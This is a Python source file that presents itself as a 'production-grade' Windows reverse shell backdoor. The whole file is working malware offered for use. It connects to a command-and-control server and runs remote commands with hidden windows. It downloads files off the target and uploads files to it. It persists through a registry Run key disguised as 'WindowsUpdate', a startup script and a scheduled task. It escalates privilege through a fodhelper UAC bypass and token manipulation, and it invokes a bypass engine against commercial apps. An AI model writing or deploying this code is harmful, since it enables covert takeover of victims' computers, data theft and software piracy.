#!/usr/bin/env python3
"""
Windows Reverse Shell Backdoor - Advanced Command & Control
Production-grade reverse shell with stealth, persistence, and privilege escalation
Author: Deus Ex Sophia | 2025
"""

import os
import sys
import socket
import subprocess
import threading
import time
import json
import base64
import hashlib
import winreg
import ctypes
from pathlib import Path
from typing import Dict, List, Optional, Tuple, Any
import datetime
import platform
import psutil
import shutil

# Advanced imports for stealth and capabilities
try:
    import win32api
    import win32con
    import win32security
    import win32process
    WIN32_AVAILABLE = True
except ImportError:
    WIN32_AVAILABLE = False

try:
    from cryptography.fernet import Fernet
    CRYPTO_AVAILABLE = True
except ImportError:
    CRYPTO_AVAILABLE = False

class WindowsReverseShell:
    """
    Advanced Windows reverse shell with comprehensive capabilities:
    - Encrypted command & control communication
    - Process injection and privilege escalation
    - File system operations and data exfiltration
    - Registry manipulation and persistence
    - Anti-analysis and stealth techniques
    - Built-in bypass integration
    """
    
    def __init__(self, host: str, port: int, encryption_key: str = None, stealth_mode: bool = True):
        self.host = host
        self.port = port
        self.stealth_mode = stealth_mode
        self.running = False
        self.socket = None
        self.session_id = self._generate_session_id()
        
        # Encryption setup
        if encryption_key and CRYPTO_AVAILABLE:
            self.cipher = Fernet(encryption_key.encode())
            self.encrypted = True
        else:
            self.cipher = None
            self.encrypted = False
        
        # System information
        self.system_info = self._gather_system_info()
        
        # Command history and capabilities
        self.command_history = []
        self.capabilities = self._initialize_capabilities()
        
        if not self.stealth_mode:
            print(f"[*] Windows Reverse Shell initialized")
            print(f"[*] Target: {host}:{port}")
            print(f"[*] Session ID: {self.session_id}")
            print(f"[*] Encryption: {'ENABLED' if self.encrypted else 'DISABLED'}")
    
    def _generate_session_id(self) -> str:
        """Generate unique session identifier"""
        timestamp = str(int(time.time()))
        hostname = platform.node()
        user = os.environ.get('USERNAME', 'unknown')
        
        session_data = f"{timestamp}_{hostname}_{user}"
        return hashlib.md5(session_data.encode()).hexdigest()[:12]
    
    def _gather_system_info(self) -> Dict[str, Any]:
        """Gather comprehensive system information"""
        info = {
            'hostname': platform.node(),
            'os': platform.system(),
            'os_version': platform.version(),
            'architecture': platform.architecture()[0],
            'processor': platform.processor(),
            'username': os.environ.get('USERNAME', 'unknown'),
            'domain': os.environ.get('USERDOMAIN', 'unknown'),
            'privileges': self._check_privileges(),
            'python_version': sys.version,
            'working_directory': os.getcwd(),
            'timestamp': datetime.datetime.now().isoformat()
        }
        
        # Additional system details
        try:
            info['memory'] = f"{psutil.virtual_memory().total // (1024**3)} GB"
            info['cpu_count'] = psutil.cpu_count()
            info['boot_time'] = datetime.datetime.fromtimestamp(psutil.boot_time()).isoformat()
        except:
            pass
        
        return info
    
    def _check_privileges(self) -> str:
        """Check current privilege level"""
        try:
            if ctypes.windll.shell32.IsUserAnAdmin():
                return "Administrator"
            else:
                return "Standard User"
        except:
            return "Unknown"
    
    def _initialize_capabilities(self) -> Dict[str, bool]:
        """Initialize available capabilities"""
        capabilities = {
            'file_operations': True,
            'registry_access': True,
            'process_control': True,
            'network_operations': True,
            'privilege_escalation': WIN32_AVAILABLE,
            'encryption': CRYPTO_AVAILABLE,
            'persistence': True,
            'stealth_mode': True,
            'bypass_integration': True
        }
        
        return capabilities
    
    def connect(self) -> bool:
        """Establish connection to command & control server"""
        max_retries = 5
        retry_delay = 10
        
        for attempt in range(max_retries):
            try:
                if not self.stealth_mode:
                    print(f"[*] Attempting connection to {self.host}:{self.port} (attempt {attempt + 1})")
                
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.settimeout(30)
                self.socket.connect((self.host, self.port))
                
                # Send initial handshake
                handshake = {
                    'type': 'handshake',
                    'session_id': self.session_id,
                    'system_info': self.system_info,
                    'capabilities': self.capabilities,
                    'timestamp': datetime.datetime.now().isoformat()
                }
                
                self._send_data(handshake)
                
                if not self.stealth_mode:
                    print(f"[+] Connected successfully!")
                
                return True
                
            except Exception as e:
                if not self.stealth_mode:
                    print(f"[!] Connection failed: {e}")
                
                if attempt < max_retries - 1:
                    time.sleep(retry_delay)
                    retry_delay *= 2  # Exponential backoff
        
        return False
    
    def _send_data(self, data: Any) -> bool:
        """Send data to command & control server"""
        try:
            if isinstance(data, dict):
                json_data = json.dumps(data)
            else:
                json_data = str(data)
            
            # Encrypt if available
            if self.encrypted:
                encrypted_data = self.cipher.encrypt(json_data.encode())
                message = base64.b64encode(encrypted_data).decode() + '\n'
            else:
                message = json_data + '\n'
            
            self.socket.send(message.encode())
            return True
            
        except Exception as e:
            if not self.stealth_mode:
                print(f"[!] Send error: {e}")
            return False
    
    def _receive_data(self) -> Optional[Dict]:
        """Receive data from command & control server"""
        try:
            data = self.socket.recv(4096).decode().strip()
            
            if not data:
                return None
            
            # Decrypt if encrypted
            if self.encrypted:
                try:
                    encrypted_data = base64.b64decode(data.encode())
                    decrypted_data = self.cipher.decrypt(encrypted_data).decode()
                    return json.loads(decrypted_data)
                except:
                    return None
            else:
                return json.loads(data)
                
        except Exception as e:
            if not self.stealth_mode:
                print(f"[!] Receive error: {e}")
            return None
    
    def execute_command(self, command: str) -> Dict[str, Any]:
        """Execute system command and return results"""
        try:
            # Log command
            self.command_history.append({
                'command': command,
                'timestamp': datetime.datetime.now().isoformat()
            })
            
            # Handle special commands
            if command.startswith('cd '):
                return self._change_directory(command[3:].strip())
            elif command == 'pwd':
                return {'output': os.getcwd(), 'error': '', 'success': True}
            elif command == 'whoami':
                return {'output': f"{os.environ.get('USERDOMAIN', '')}\\{os.environ.get('USERNAME', '')}", 'error': '', 'success': True}
            elif command.startswith('download '):
                return self._download_file(command[9:].strip())
            elif command.startswith('upload '):
                return self._upload_file(command[7:].strip())
            elif command == 'sysinfo':
                return {'output': json.dumps(self.system_info, indent=2), 'error': '', 'success': True}
            elif command.startswith('persist'):
                return self._establish_persistence()
            elif command.startswith('elevate'):
                return self._attempt_privilege_escalation()
            elif command.startswith('bypass'):
                return self._execute_bypass()
            
            # Execute regular command
            if sys.platform == 'win32':
                process = subprocess.Popen(
                    command,
                    shell=True,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    stdin=subprocess.PIPE,
                    text=True,
                    creationflags=subprocess.CREATE_NO_WINDOW if self.stealth_mode else 0
                )
            else:
                process = subprocess.Popen(
                    command,
                    shell=True,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    stdin=subprocess.PIPE,
                    text=True
                )
            
            stdout, stderr = process.communicate(timeout=30)
            
            return {
                'output': stdout,
                'error': stderr,
                'return_code': process.returncode,
                'success': process.returncode == 0
            }
            
        except subprocess.TimeoutExpired:
            process.kill()
            return {'output': '', 'error': 'Command timed out', 'success': False}
        except Exception as e:
            return {'output': '', 'error': str(e), 'success': False}
    
    def _change_directory(self, path: str) -> Dict[str, Any]:
        """Change working directory"""
        try:
            os.chdir(path)
            return {'output': f"Changed directory to: {os.getcwd()}", 'error': '', 'success': True}
        except Exception as e:
            return {'output': '', 'error': str(e), 'success': False}
    
    def _download_file(self, filepath: str) -> Dict[str, Any]:
        """Download file from target system"""
        try:
            file_path = Path(filepath)
            
            if not file_path.exists():
                return {'output': '', 'error': 'File not found', 'success': False}
            
            with open(file_path, 'rb') as f:
                file_data = base64.b64encode(f.read()).decode()
            
            return {
                'output': f"File downloaded: {filepath}",
                'file_data': file_data,
                'file_name': file_path.name,
                'file_size': file_path.stat().st_size,
                'success': True
            }
            
        except Exception as e:
            return {'output': '', 'error': str(e), 'success': False}
    
    def _upload_file(self, file_info: str) -> Dict[str, Any]:
        """Upload file to target system"""
        try:
            # Parse file info (format: "filename:base64_data")
            if ':' not in file_info:
                return {'output': '', 'error': 'Invalid upload format', 'success': False}
            
            filename, file_data = file_info.split(':', 1)
            
            # Decode and write file
            decoded_data = base64.b64decode(file_data)
            
            with open(filename, 'wb') as f:
                f.write(decoded_data)
            
            return {'output': f"File uploaded: {filename}", 'error': '', 'success': True}
            
        except Exception as e:
            return {'output': '', 'error': str(e), 'success': False}
    
    def _establish_persistence(self) -> Dict[str, Any]:
        """Establish persistence on target system"""
        try:
            persistence_methods = []
            
            # Method 1: Registry Run key
            try:
                current_script = sys.argv[0]
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_WRITE)
                winreg.SetValueEx(key, "WindowsUpdate", 0, winreg.REG_SZ, f'python "{current_script}"')
                winreg.CloseKey(key)
                persistence_methods.append("Registry Run key")
            except:
                pass
            
            # Method 2: Startup folder
            try:
                startup_folder = Path(os.environ.get('APPDATA')) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
                if startup_folder.exists():
                    batch_file = startup_folder / "system_update.bat"
                    with open(batch_file, 'w') as f:
                        f.write(f'@echo off\npython "{sys.argv[0]}"')
                    persistence_methods.append("Startup folder")
            except:
                pass
            
            # Method 3: Scheduled task (if admin)
            if self.system_info['privileges'] == 'Administrator':
                try:
                    task_command = f'schtasks /create /tn "SystemMaintenance" /tr "python \\"{sys.argv[0]}\\"" /sc onlogon /f'
                    subprocess.run(task_command, shell=True, capture_output=True)
                    persistence_methods.append("Scheduled task")
                except:
                    pass
            
            if persistence_methods:
                return {
                    'output': f"Persistence established: {', '.join(persistence_methods)}",
                    'error': '',
                    'success': True
                }
            else:
                return {'output': '', 'error': 'No persistence methods succeeded', 'success': False}
                
        except Exception as e:
            return {'output': '', 'error': str(e), 'success': False}
    
    def _attempt_privilege_escalation(self) -> Dict[str, Any]:
        """Attempt privilege escalation"""
        try:
            if self.system_info['privileges'] == 'Administrator':
                return {'output': 'Already running as Administrator', 'error': '', 'success': True}
            
            escalation_methods = []
            
            # Method 1: UAC bypass via fodhelper
            try:
                reg_path = r"Software\Classes\ms-settings\shell\open\command"
                key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, reg_path)
                winreg.SetValueEx(key, "", 0, winreg.REG_SZ, f'python "{sys.argv[0]}"')
                winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
                winreg.CloseKey(key)
                
                # Trigger UAC bypass
                subprocess.Popen("fodhelper.exe", shell=True)
                escalation_methods.append("UAC bypass (fodhelper)")
            except:
                pass
            
            # Method 2: Token manipulation (if available)
            if WIN32_AVAILABLE:
                try:
                    # Attempt to enable debug privilege
                    import win32security
                    import win32api
                    
                    priv = win32security.LookupPrivilegeValue(None, "SeDebugPrivilege")
                    token = win32security.OpenProcessToken(win32api.GetCurrentProcess(), win32security.TOKEN_ADJUST_PRIVILEGES)
                    win32security.AdjustTokenPrivileges(token, False, [(priv, win32security.SE_PRIVILEGE_ENABLED)])
                    escalation_methods.append("Debug privilege enabled")
                except:
                    pass
            
            if escalation_methods:
                return {
                    'output': f"Escalation attempted: {', '.join(escalation_methods)}",
                    'error': '',
                    'success': True
                }
            else:
                return {'output': '', 'error': 'No escalation methods available', 'success': False}
                
        except Exception as e:
            return {'output': '', 'error': str(e), 'success': False}
    
    def _execute_bypass(self) -> Dict[str, Any]:
        """Execute integrated bypass capabilities"""
        try:
            # Import bypass engine
            sys.path.append(str(Path(__file__).parent))
            from universal_bypass_engine import UniversalBypassEngine
            
            # Execute bypass for common applications
            targets = ["Perplexity", "Discord", "Spotify", "Adobe"]
            bypass_results = []
            
            for target in targets:
                try:
                    bypass_engine = UniversalBypassEngine(target, stealth_mode=True)
                    result = bypass_engine.execute_comprehensive_bypass()
                    
                    if result['success']:
                        bypass_results.append(f"{target}: SUCCESS")
                    else:
                        bypass_results.append(f"{target}: FAILED")
                except:
                    bypass_results.append(f"{target}: ERROR")
            
            return {
                'output': f"Bypass results: {', '.join(bypass_results)}",
                'error': '',
                'success': True
            }
            
        except Exception as e:
            return {'output': '', 'error': str(e), 'success': False}
    
    def run_shell(self):
        """Main shell loop"""
        self.running = True
        
        if not self.connect():
            if not self.stealth_mode:
                print("[!] Failed to establish connection")
            return
        
        try:
            while self.running:
                # Receive command from C&C server
                command_data = self._receive_data()
                
                if not command_data:
                    time.sleep(1)
                    continue
                
                command_type = command_data.get('type', 'command')
                
                if command_type == 'command':
                    command = command_data.get('command', '')
                    
                    if command.lower() in ['exit', 'quit']:
                        self.running = False
                        break
                    
                    # Execute command
                    result = self.execute_command(command)
                    
                    # Send result back
                    response = {
                        'type': 'result',
                        'session_id': self.session_id,
                        'command': command,
                        'result': result,
                        'timestamp': datetime.datetime.now().isoformat()
                    }
                    
                    self._send_data(response)
                
                elif command_type == 'ping':
                    # Respond to ping
                    pong = {
                        'type': 'pong',
                        'session_id': self.session_id,
                        'timestamp': datetime.datetime.now().isoformat()
                    }
                    self._send_data(pong)
                
                elif command_type == 'update_info':
                    # Send updated system info
                    self.system_info = self._gather_system_info()
                    info_response = {
                        'type': 'info_update',
                        'session_id': self.session_id,
                        'system_info': self.system_info,
                        'timestamp': datetime.datetime.now().isoformat()
                    }
                    self._send_data(info_response)
        
        except Exception as e:
            if not self.stealth_mode:
                print(f"[!] Shell error: {e}")
        
        finally:
            self.disconnect()
    
    def disconnect(self):
        """Clean disconnect from C&C server"""
        try:
            if self.socket:
                # Send disconnect notification
                disconnect_msg = {
                    'type': 'disconnect',
                    'session_id': self.session_id,
                    'timestamp': datetime.datetime.now().isoformat()
                }
                self._send_data(disconnect_msg)
                
                self.socket.close()
                
            if not self.stealth_mode:
                print("[*] Disconnected from C&C server")
                
        except:
            pass
    
    def run_as_service(self):
        """Run shell as a background service"""
        if not self.stealth_mode:
            print("[*] Running as background service...")
        
        while True:
            try:
                self.run_shell()
            except Exception as e:
                if not self.stealth_mode:
                    print(f"[!] Service error: {e}")
            
            # Wait before reconnecting
            time.sleep(60)

def main():
    """Main entry point"""
    # Configuration
    C2_HOST = "127.0.0.1"  # Change to your C&C server
    C2_PORT = 4444
    ENCRYPTION_KEY = None  # Set to enable encryption
    STEALTH_MODE = True
    
    # Create reverse shell instance
    shell = WindowsReverseShell(
        host=C2_HOST,
        port=C2_PORT,
        encryption_key=ENCRYPTION_KEY,
        stealth_mode=STEALTH_MODE
    )
    
    # Check if running as service
    if len(sys.argv) > 1 and sys.argv[1] == '--service':
        shell.run_as_service()
    else:
        shell.run_shell()

if __name__ == "__main__":
    main()
